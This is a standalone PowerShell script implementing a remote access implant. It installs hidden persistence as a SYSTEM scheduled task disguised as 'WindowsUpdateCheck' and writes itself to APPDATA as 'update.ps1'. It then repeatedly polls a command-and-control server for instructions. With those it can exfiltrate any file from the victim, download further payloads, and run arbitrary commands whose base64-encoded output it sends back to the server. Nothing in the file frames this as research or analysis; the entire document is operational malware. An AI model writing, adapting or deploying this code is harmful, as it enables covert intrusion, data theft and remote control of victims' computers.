# Config
$C2Server = "yourusername.pythonanywhere.com"
$C2Port = 80
$VictimID = "victim-$env:COMPUTERNAME"
$CheckinInterval = 30
$ImplantPath = "$env:APPDATA\update.ps1"

# Persistence: Create scheduled task
$TaskName = "WindowsUpdateCheck"
$TaskAction = New-ScheduledTaskAction -Execute "powershell.exe" -Argument "-WindowStyle Hidden -ExecutionPolicy Bypass -File `"$ImplantPath`""
$TaskTrigger = New-ScheduledTaskTrigger -AtLogOn
$TaskSettings = New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -StartWhenAvailable
Register-ScheduledTask -TaskName $TaskName -Action $TaskAction -Trigger $TaskTrigger -Settings $TaskSettings -Force -User "SYSTEM" | Out-Null

# Write implant to disk
$ImplantScript = @"
`$C2Server = '$C2Server'
`$C2Port = $C2Port
`$VictimID = '$VictimID'
`$CheckinInterval = $CheckinInterval

function Upload-File(`$filePath) {
    try {
        `$fileBytes = [System.IO.File]::ReadAllBytes(`$filePath)
        `$fileName = [System.IO.Path]::GetFileName(`$filePath)
        `$boundary = [System.Guid]::NewGuid().ToString()
        `$body = [System.Text.Encoding]::ASCII.GetString(`$fileBytes)
        `$request = [System.Net.WebRequest]::Create("http://`$C2Server`:`$C2Port/upload?id=`$VictimID&filename=`$fileName")
        `$request.Method = 'POST'
        `$request.ContentType = 'application/octet-stream'
        `$stream = `$request.GetRequestStream()
        `$stream.Write(`$fileBytes, 0, `$fileBytes.Length)
        `$stream.Close()
        `$response = `$request.GetResponse()
        `$response.Close()
    } catch {}
}

while (`$true) {
    try {
        `$uri = 'http://`$C2Server`:`$C2Port/checkin?id=`$VictimID'
        `$response = Invoke-WebRequest -Uri `$uri -UseBasicParsing -TimeoutSec 10
        `$data = `$response.Content | ConvertFrom-Json
        if (`$data.command) {
            if (`$data.command -like 'upload *') {
                `$filePath = `$data.command -replace 'upload ', ''
                Upload-File `$filePath
            } elseif (`$data.command -like 'download *') {
                `$url = `$data.command -replace 'download ', ''
                `$fileName = [System.IO.Path]::GetFileName(`$url)
                Invoke-WebRequest -Uri `$url -OutFile `"`$env:TEMP\`$fileName`" -UseBasicParsing
                `$output = 'Downloaded to ' + `$env:TEMP + '\`$fileName'
            } else {
                `$output = Invoke-Expression `$data.command 2>&1 | Out-String
            }
            `$encodedOutput = [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes(`$output))
            `$encodedCmd = [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes(`$data.command))
            `$execUri = 'http://`$C2Server`:`$C2Port/exec?id=`$VictimID&cmd=`$encodedCmd&output=`$encodedOutput'
            Invoke-WebRequest -Uri `$execUri -Method POST -UseBasicParsing | Out-Null
        }
    } catch {}
    Start-Sleep -Seconds `$CheckinInterval
}
"@
Set-Content -Path $ImplantPath -Value $ImplantScript

# Run implant
powershell.exe -WindowStyle Hidden -ExecutionPolicy Bypass -Command $ImplantScript